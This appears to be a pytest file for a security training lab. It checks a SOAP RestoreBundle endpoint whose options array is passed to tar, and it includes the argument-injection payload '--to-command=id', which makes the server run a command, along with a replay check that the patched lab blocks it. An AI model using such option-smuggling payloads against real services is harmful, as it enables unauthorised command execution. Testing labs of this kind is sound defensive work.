"""Lab 28 soap-bundle-options-array, end to end through the NexaOps port (the gateway) with the API key from My
account: an item of RestoreBundle's options array becomes a tar option that runs a program."""
from __future__ import annotations

import re

from conftest import secure_then_restore

LAB = "soap-bundle-options-array"
NS = "urn:nexaops:agent:bundles:v1"


def restore(api, *options, bundle="fra1-mon-01-config.tar"):
    items = "".join(f"<item>{o}</item>" for o in options)
    return api.soap("AgentBundles", NS, f"<t:RestoreBundle><bundleName>{bundle}</bundleName>"
                                        f"<options>{items}</options></t:RestoreBundle>",
                    action=f"{NS}/RestoreBundle")


def test_lab28_soap_bundle_options_array(api, academy):
    academy.fresh(LAB)

    wsdl = api.get("/soap/AgentBundles?wsdl", auth=False)
    assert wsdl.status_code == 200 and 'type="tns:ArrayOfString"' in wsdl.text
    listed = api.soap("AgentBundles", NS, "<t:ListBundles/>", action=f"{NS}/ListBundles")
    assert listed.status_code == 200 and len(re.findall(r"<name>[^<]+\.tar</name>", listed.text)) == 3
    plain = restore(api)
    assert plain.status_code == 200 and "<item>fra1-mon-01/agent.yaml</item>" in plain.text, plain.text
    stripped = restore(api, "--strip-components=1")
    assert "<item>agent.yaml</item>" in stripped.text
    refused = restore(api, "id")
    assert refused.status_code == 500 and "Each option must start with" in refused.text

    exploit = restore(api, "--to-command=id")
    assert exploit.status_code == 200 and "<item>uid=10001(svc-agent)" in exploit.text, exploit.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = restore(api, "--to-command=id")
        assert blocked.status_code == 500 and "Unsupported option" in blocked.text, blocked.text
        assert "uid=" not in blocked.text

    def still_works():
        again = restore(api, "--strip-components=1", "-v")
        assert again.status_code == 200 and "<item>agent.yaml</item>" in again.text

    secure_then_restore(academy, LAB, replay, still_works=still_works)
